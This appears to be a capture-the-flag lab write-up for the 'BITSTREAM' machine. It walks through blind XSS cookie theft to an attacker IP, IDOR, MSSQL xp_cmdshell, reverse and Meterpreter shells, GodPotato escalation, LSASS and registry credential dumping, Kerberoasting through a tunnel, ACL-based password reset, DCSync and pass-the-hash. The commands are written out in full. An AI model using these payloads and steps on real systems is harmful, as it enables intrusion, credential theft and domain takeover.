---
title: "HackSmarter BITSTREAM Writeup"
date: 2026-12-08
categories: [hacksmarter]
tags: [writeup, ad]
---

// writeup

# HackSmarter BITSTREAM

Add `web.bitstream.hsm` to `/etc/hosts` before starting.

---

## Machine 1

### Recon

nmap reveals ports 22 (SSH) and 80 (HTTP).

![nmap scan results](/assets/img/bitstream/Pasted image 20261114184257.png)

### Blind XSS → Session Hijack

The `/quote` page has a "request info" field that gets reviewed by staff, making it a blind XSS target. First confirm execution with a probe:

```javascript
<body onload="new Image().src='http://192.168.211.2/company_name'">
```

Then steal the session cookie:

```javascript
<body onload="new Image().src='http://192.168.211.2?c='+document['cookie'];">
```

![XSS cookie capture](/assets/img/bitstream/Pasted image 20261114193737.png)

Set the captured value as `session_id` in the browser via DevTools → Application → Storage → Cookies.

### IDOR → Credential Leak

Browsing the portal reveals emails and a user list. The internal messaging endpoint doesn't validate object ownership — iterating message IDs exposes other users' messages.

![IDOR message enumeration](/assets/img/bitstream/Pasted image 20261114194749.png)

This leaks the MSSQL service account credentials: `sql_svc:SQL_Svc_P@ss_99!`

---

## Subnet 2 — MSSQL Server (10.0.1.7)

### Recon

nmap scan of 10.0.1.7 reveals MSSQL open.

![subnet 2 nmap](/assets/img/bitstream/Pasted image 20261115174833.png)

![mssql port detail](/assets/img/bitstream/Pasted image 20261115180126.png)

> Tried Responder + ntlmrelayx to relay credentials — dead end. Connected directly instead.

### MSSQL Code Execution

```bash
impacket-mssqlclient sql_svc:'SQL_Svc_P@ss_99!'@10.0.1.7
```

![mssqlclient connected](/assets/img/bitstream/Pasted image 20261115181838.png)

Enable `xp_cmdshell`:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
xp_cmdshell 'whoami';
```

Execute a PowerShell base64 reverse shell from [revshells.com](https://revshells.com) (PowerShell #3 Base64) via `xp_cmdshell` to get an initial shell.

![reverse shell caught](/assets/img/bitstream/Pasted image 20261115184348.png)

Upgrade to a Meterpreter session using msfvenom + multi/handler:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<tun0> LPORT=4444 -f exe -o shell.exe
```

```bash
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <tun0>
set LPORT 4444
run
```

![meterpreter session](/assets/img/bitstream/Pasted image 20261115184832.png)

---

## Privilege Escalation — GodPotato

The service account has `SeImpersonatePrivilege`. Use GodPotato to escalate to SYSTEM.

![SeImpersonatePrivilege](/assets/img/bitstream/Pasted image 20261115185226.png)

![godpotato upload](/assets/img/bitstream/Pasted image 20261115190616.png)

![godpotato execution](/assets/img/bitstream/Pasted image 20261115190647.png)

![SYSTEM shell confirmed](/assets/img/bitstream/Pasted image 20261115190839.png)

Set up a second listener to catch the SYSTEM shell, generate another payload with msfvenom, and execute it through GodPotato:

![msfvenom payload](/assets/img/bitstream/Pasted image 20261115191353.png)

![payload upload](/assets/img/bitstream/Pasted image 20261115191425.png)

![payload execute](/assets/img/bitstream/Pasted image 20261115191532.png)

![SYSTEM meterpreter](/assets/img/bitstream/Pasted image 20261115191546.png)

---

## LSASS Dump → Domain User

From SYSTEM, dump LSASS and extract credentials with Pypykatz:

```bash
pypykatz lsa minidump lsass.dmp
```

![lsass dump](/assets/img/bitstream/Pasted image 20261115191844.png)

Cracking the admin hash for WinRM failed. Instead, dump registry hives:

```bash
impacket-secretsdump -security SECURITY
```

![secretsdump attempt](/assets/img/bitstream/Pasted image 20261115193136.png)

![secretsdump output](/assets/img/bitstream/Pasted image 20261115193402.png)

![secrets detail](/assets/img/bitstream/Pasted image 20261115193449.png)

![secrets detail 2](/assets/img/bitstream/Pasted image 20261115193504.png)

Save the registry hives on the target:

```powershell
REG SAVE HKLM\SYSTEM C:\Windows\Temp\SYSTEM
REG SAVE HKLM\SECURITY C:\Windows\Temp\SECURITY
```

![reg save](/assets/img/bitstream/Pasted image 20261115193601.png)

![reg save output](/assets/img/bitstream/Pasted image 20261115193607.png)

Download the files and parse locally:

![file download](/assets/img/bitstream/Pasted image 20261115193659.png)

![secretsdump parse](/assets/img/bitstream/Pasted image 20261115193813.png)

Got a hash for `bob`. Crack it:

![hash identified](/assets/img/bitstream/Pasted image 20261115194111.png)

```bash
hashcat -m 2100 bob.hash /usr/share/wordlists/rockyou.txt
```

![hashcat result](/assets/img/bitstream/Pasted image 20261115194421.png)

**`bob:pokemon`**

---

## Kerberoasting

Confirm `bob` is a domain user via SMB against the workstation (10.0.1.6):

![smb auth check](/assets/img/bitstream/Pasted image 20261201180800.png)

Run SharpHound and import into BloodHound (default creds `neo4j:neo4j`):

![bloodhound import](/assets/img/bitstream/Pasted image 20261201183434.png)

BloodHound identifies a Kerberoastable account:

![kerberoastable user](/assets/img/bitstream/Pasted image 20261201185548.png)

Direct Kerberoasting fails because the DC (10.0.2.5) is in a separate subnet we can't reach. Set up Ligolo-ng to tunnel through the MSSQL server:

```bash
# Kali
./proxy -selfcert -laddr 0.0.0.0:11601

# Target (upload and run agent)
agent.exe -connect <tun0>:11601 -ignore-cert
```

![ligolo agent running](/assets/img/bitstream/Pasted image 20261204184040.png)

![ligolo tunnel up](/assets/img/bitstream/Pasted image 20261204184051.png)

Kerberoast through the tunnel:

```bash
impacket-GetUserSPNs bitstream.hsm/bob:pokemon -dc-ip 10.0.2.5 -request -outputfile hash.txt
```

![getuserSPNs output](/assets/img/bitstream/Pasted image 20261204184253.png)

![ticket captured](/assets/img/bitstream/Pasted image 20261204184321.png)

```bash
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt
```

**`eddie:superman`**

---

## Workstation (10.0.1.6) — Lateral Movement

```bash
nxc smb 10.0.1.6 -u "eddie" -p "superman"
nxc rdp 10.0.1.6 -u "eddie" -p "superman"
```

![nxc rdp auth](/assets/img/bitstream/Pasted image 20261204184737.png)

```bash
xfreerdp /u:eddie /p:superman /v:10.0.1.6
```

![RDP session](/assets/img/bitstream/Pasted image 20261204184817.png)

Enumerate saved credentials:

```bash
cmdkey /list
```

![cmdkey output](/assets/img/bitstream/Pasted image 20261204185005.png)

![credential manager](/assets/img/bitstream/Pasted image 20261204185831.png)

BloodHound shows the user recovered from saved credentials has **GenericAll** over another account — a misconfiguration, not a CVE.

![bloodhound ACL path](/assets/img/bitstream/Pasted image 20261204192957.png)

![genericall detail](/assets/img/bitstream/Pasted image 20261204195817.png)

---

## ACL Abuse → GenericAll → File Share

Force a password reset on the target account via rpcclient:

![rpcclient](/assets/img/bitstream/Pasted image 20261208182441.png)

```bash
rpcclient -U "bitstream.hsm/<controlled_user>%<password>" 10.0.2.5
rpcclient $> setuserinfo2 James 23 'Newpass123!'
```

![setuserinfo2](/assets/img/bitstream/Pasted image 20261208182552.png)

![password reset confirmed](/assets/img/bitstream/Pasted image 20261208182737.png)

![smb access](/assets/img/bitstream/Pasted image 20261208182820.png)

![file share contents](/assets/img/bitstream/Pasted image 20261208182945.png)

![backup script](/assets/img/bitstream/Pasted image 20261208183117.png)

No RDP access for James. Connect via smbclient to browse the share:

```bash
impacket-smbclient <user>:'<password>'@10.0.2.5
```

![smbclient session](/assets/img/bitstream/Pasted image 20261208183144.png)

A backup script on the share contains plaintext credentials for a service account with replication rights.

---

## DCSync → Domain Admin

The service account has DS-Replication rights. Run secretsdump to perform DCSync:

```bash
impacket-secretsdump bitstream.hsm/<svc_account>:'<password>'@10.0.2.5
```

![secretsdump dcsync](/assets/img/bitstream/Pasted image 20261208183556.png)

Pass the Administrator hash:

```bash
nxc winrm 10.0.2.5 -u administrator -H '<NTLM_hash>'
```

![nxc winrm PTH](/assets/img/bitstream/Pasted image 20261208183741.png)

```bash
evil-winrm -i 10.0.2.5 -u administrator -H '<NTLM_hash>'
```

![evil-winrm admin shell](/assets/img/bitstream/Pasted image 20261208183822.png)

![root flag](/assets/img/bitstream/Pasted image 20261208183831.png)

Room done.
